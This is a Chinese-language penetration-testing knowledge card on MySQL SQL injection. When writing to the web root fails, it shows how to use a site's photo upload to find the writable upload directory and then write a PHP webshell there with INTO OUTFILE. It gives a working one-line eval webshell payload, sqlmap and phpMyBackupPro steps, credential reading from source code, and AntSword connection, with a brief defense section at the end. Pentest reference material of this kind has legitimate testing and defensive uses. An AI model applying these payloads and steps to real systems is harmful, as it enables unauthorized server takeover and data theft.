---
id: web-generic-sqli-mysql-outfile-upload-dir-writable-discovery-webshell
title: SQL 注入 INTO OUTFILE 写 Web 根失败时：先用站点照片上传确认唯一可写目录，再把 PHP 马写入 upload 目录
type: scenario
domain: web
path: web/generic/sqli
technique: sqli-outfile-writable-upload-dir-discovery
tags:
- sqli
- mysql
- into-outfile
- file-write
- webshell
- upload-directory
- writable-directory
- php
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V864
  verified_at: '2026-11-16T15:08:05+08:00'
  notes: 已对照原文与23张图核对：数字型注入+explode 截空格、sqlmap space2comment/is-dba/FreeBSD/Apache2.2.25/PHP5.2.17、phpMyBackupPro secure_file_priv 空、general_log_file 改路径报错、后台上传照片回显 upload/people/2772afdb....jpg、OUTFILE 写入成功、蚁剑连接、出站54454 均一致。已修正卡片路径错误：上传响应中的 hash 是图片文件名（upload/people/2772afdb....jpg），不是子目录；原文 SQL 落盘路径（中段模糊）末尾为 people/1.php，卡片原先的 upload/people/<hash>/ 目录写法已改为 upload/people/，PoC/步骤同步修正（staging 与 knowledge 同步）。HTTPS/absolute path 细节未在原文给出，卡片 PoC 以 /home/db/www/xxx/upload/people/e1.php 作示例；未复跑 PoC
url: /docs/web/generic/sqli/web-generic-sqli-mysql-outfile-upload-dir-writable-discovery-webshell/
draft: false
kb_aliases:
- INTO OUTFILE 写马失败 上传目录
- 可写目录探测 上传功能
- SQL 注入写上传目录
- 上传目录 getshell
- phpMyBackupPro SQL 执行写马
---

## 一句话结论

当 SQL 注入账号是 DBA、`secure_file_priv` 为空，但 `INTO OUTFILE`/`general_log` 往 Web 根或常见目录写 shell 全部失败时，先利用站点自身的文件上传功能（如后台照片上传）拿到一个**成功落盘且回显路径**的文件，据此确认唯一可写的目录（本例 `/home/db/www/<站点>/upload/people/`），再把 `SELECT '<?php ... ?>' INTO OUTFILE '<该目录>/e1.php'` 指向该目录，即可写入可访问的 WebShell。

## 原理

- MySQL `INTO OUTFILE` 写入由 mysqld 进程执行，**能否成功取决于 mysqld 运行用户对目标目录的写权限**，与当前数据库账号是否为 DBA 无关；`secure_file_priv` 为空只说明没有路径白名单限制，不代表目标目录可写。
- 站点通常会把 Web 根设为只读、仅上传目录可写（本例除上传目录外均不可写，这正是先前 Web 根写马失败的原因）。因此「哪里可写」可以通过站点的上传功能反推：
  - 登录后台，在人员资料/照片上传处上传一个正常图片；
  - 响应 HTML 回显了落盘路径 `upload/people/2772afdb....jpg`（其中 hash 为图片文件名而非子目录），说明该目录（upload/people/）对 Web 进程可写且可访问；
  - 再用数据库写文件能力写入同一目录，即可绕过目录权限限制。
- 原文环境：SQL 注入点为数字型、空格被 `explode(" ", $id)[0]` 截断，用 `/**/` 代替空格；sqlmap `space2comment` 探测出 DBA；`load_file('/')` 在 FreeBSD 上可列出根目录用于找 Web 根；通过读取源码得到 MySQL root 凭据，再经 phpMyBackupPro 的 SQL 执行界面（本地 3306，外连被绑 IP 阻止）执行 `INTO OUTFILE`。
- 选择上传目录作为写马目标还有一个好处：该目录天然可通过 HTTP 访问、且通常不会被「禁止脚本执行」处理（本例可直接执行 PHP），写入即用。

## 触发条件

- 存在可执行 `UNION`/堆叠语句或可直接执行 SQL 的注入点/数据库管理面板；数据库用户有 `FILE` 权限且 `secure_file_priv` 为空或包含目标目录。
- 目标站点的 Web 根不可写（`INTO OUTFILE` 到 Web 根/general_log 改日志路径均失败），但站点上传功能可用并回显文件落盘路径。
- 上传目录与 Web 同机（或共享可写挂载），且 Web 服务器会解析写入的 `.php` 扩展名。

## 利用步骤

1. 确认注入权限：`--is-dba`/`SHOW VARIABLES LIKE 'secure_file_priv'`（本例结果为空、DBA=True）。
2. 尝试常规写马：`UNION SELECT ... INTO OUTFILE '<webroot>/x.php'`；失败且 `SET GLOBAL general_log_file='<webroot>/1.php'` 也报 “can't be set to the value” 时，判断为目录写权限问题。
3. 登录站点后台，使用照片/附件上传功能上传一张正常图片，从响应 HTML 中提取落盘路径（如 `upload/people/2772afdb....jpg`），确定可写目录的绝对/相对路径。
4. 通过 SQL 注入点或数据库管理面板（本例 phpMyBackupPro）执行：
   ```sql
   select '<?php @eval($_REQUEST["a"]);?>' into outfile '/home/db/www/<站点>/upload/people/e1.php';
   ```
5. 访问 `http://target/upload/people/e1.php`，蚁剑连接（本例因 WAF 拦 UA 需改客户端 UA，见关联卡）。
6. 拿到 www 权限后做回连与提权评估（本例内核过高、SUID/计划任务/第三方服务均无可利用，未提权）。

## PoC

```sql
select '<?php @eval($_REQUEST["a"]);?>' into outfile '/home/db/www/xxx/upload/people/e1.php'
```

上传确认可写目录的响应片段（原文）：

```html
... 相片： <br> <img src="upload/people/2772afdb920cc0787898cb2b74bd7efa.jpg" width="200" ...>
```

## 变体与关联

- 通用 INTO OUTFILE/general_log 写马的前提与语法见 [[web-generic-sqli-mysql-outfile-general-log-webshell]]；本卡补充的是「Web 根不可写时如何发现可写目录」。
- 路径发现：[[web-generic-sqli-mysql-union-load-file-read]]（LOAD_FILE 读文件）、[[web-generic-sqli-mysql-load-file-root-directory-listing-freebsd]]（FreeBSD 下 LOAD_FILE('/') 列目录）。
- 上传目录探测思路也可推广：头像/附件/导入导出/临时目录等任何回显路径的上传点，都可作为「可写目录探测器」。
- 拿到 shell 后的工具连接被 WAF 拦截与 UA 修改见 [[pentest-c2-antsword-user-agent-waf-bypass]]。

## 检测与防御

- 数据库：业务账号不授予 `FILE`；`secure_file_priv` 固定目录或 NULL；监控 `INTO OUTFILE`/`general_log_file` 语句。
- Web：上传目录与站点代码目录隔离，上传目录禁止 PHP 解析（`RemoveHandler`/`location ~ \.php$ { deny all; }`），上传文件随机名且重命名去扩展名；Web 根只读、上传目录单独可写并限制大小/类型。
- 检测：同一时间段出现「后台上传图片成功」与「上传目录新增 `.php` 小文件」；SQL 日志出现 `INTO OUTFILE` 指向 upload 目录；访问上传目录下 PHP 文件的请求。
